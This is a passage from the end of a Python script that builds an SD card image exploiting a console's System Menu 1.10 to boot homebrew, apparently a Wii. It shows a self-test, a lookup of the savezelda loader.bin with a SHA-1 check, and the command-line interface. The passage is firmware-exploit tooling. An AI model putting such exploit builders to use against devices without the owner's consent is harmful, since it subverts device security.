              f"BOOT.ELF@0x{p.bootelf_dirent_off:X}:{gbe==b'BOOT    ELF'}")
        ok &= gbe == b"BOOT    ELF" and gdol == b"BOOT    DOL"

    print("SELF-TEST", "PASS" if ok else "FAIL")
    return ok

# ======================================================================
#  loader discovery (savezelda two-stage) + CLI
# ======================================================================
LOADER_SHA1 = "e79af9feff38ce2ec217efce228a888d0a7b1166"   # savezelda loader.bin

def find_loader(arg):
    from pathlib import Path
    cands = []
    if arg:
        cands.append(Path(arg))
    here = Path(__file__).resolve().parent
    cands += [here / "loader.bin", Path.cwd() / "loader.bin"]
    for c in cands:
        if c.is_file():
            return str(c)
    sys.exit("savezelda loader.bin not found. Put it beside this script or pass --loader PATH.\n"
             "(Same loader.bin as the other writin'dirdy / freebird builds; sha1 " + LOADER_SHA1 + ")")

def main(argv=None):
    ap = argparse.ArgumentParser(
        description="Portable writin'dirdy SD image builder (System Menu 1.10 'starlight' / SESWIIFC000056).")
    ap.add_argument("--elf", help="homebrew to boot: a PPC ELF or DOL "
                                  "(direct -> A:/BOOT.DOL; with --loader -> streamed as BOOT.ELF)")
    ap.add_argument("--save-id", default="RABA",
                    help="4-char ID of a title/save on YOUR console the menu can restore (default RABA)")
    ap.add_argument("--loader", nargs="?", const="", metavar="loader.bin",
                    help="savezelda loader.bin -> two-stage, for payloads over the 512 KiB staging cap "
                         "(bare --loader searches beside this script, or ./loader.bin)")
    ap.add_argument("-o", "--out", default="writin_dirdy_110_card.img", help="output image path")
    ap.add_argument("--volume-mib", type=int, default=None,
                    help="volume size in MiB (default ~34; min = FAT32 floor)")
    ap.add_argument("--self-test", action="store_true")
    ap.add_argument("--proof", help="known-good direct proof .raw for cross-check")
    ap.add_argument("--bootelf", help="known-good savezelda proof .raw for cross-check")
    a = ap.parse_args(argv)

    if a.self_test:
        sys.exit(0 if self_test(a.proof, a.bootelf) else 1)
    if not a.elf:
        ap.error("give homebrew with --elf, or use --self-test")
    tid = a.save_id.encode()
    if len(tid) != 4:
        sys.exit("error: --save-id must be exactly 4 characters")
    p = BOOTIRD_110
    totsec = (a.volume_mib * 1024 * 1024 // SECTOR) if a.volume_mib else None

    loader_path = None
    if a.loader is not None:                       # --loader present (with or without a value)
        loader_path = find_loader(a.loader or None)
        if hashlib.sha1(open(loader_path, "rb").read()).hexdigest() != LOADER_SHA1:
            print("warning: loader.bin sha1 != the known-good savezelda loader", file=sys.stderr)

    print(f"writin_dirdy_110: {a.elf} -> {a.out}  (save-id {a.save_id}, profile {p.name})")
    img = build_card(p, tid, a.elf, loader_path, totsec)
    open(a.out, "wb").write(img)
    print(f"OK  wrote {a.out} ({len(img)//(1<<20)} MiB). Flash the whole image to SD. HARDWARE ONLY.")


if __name__ == "__main__":
    main()
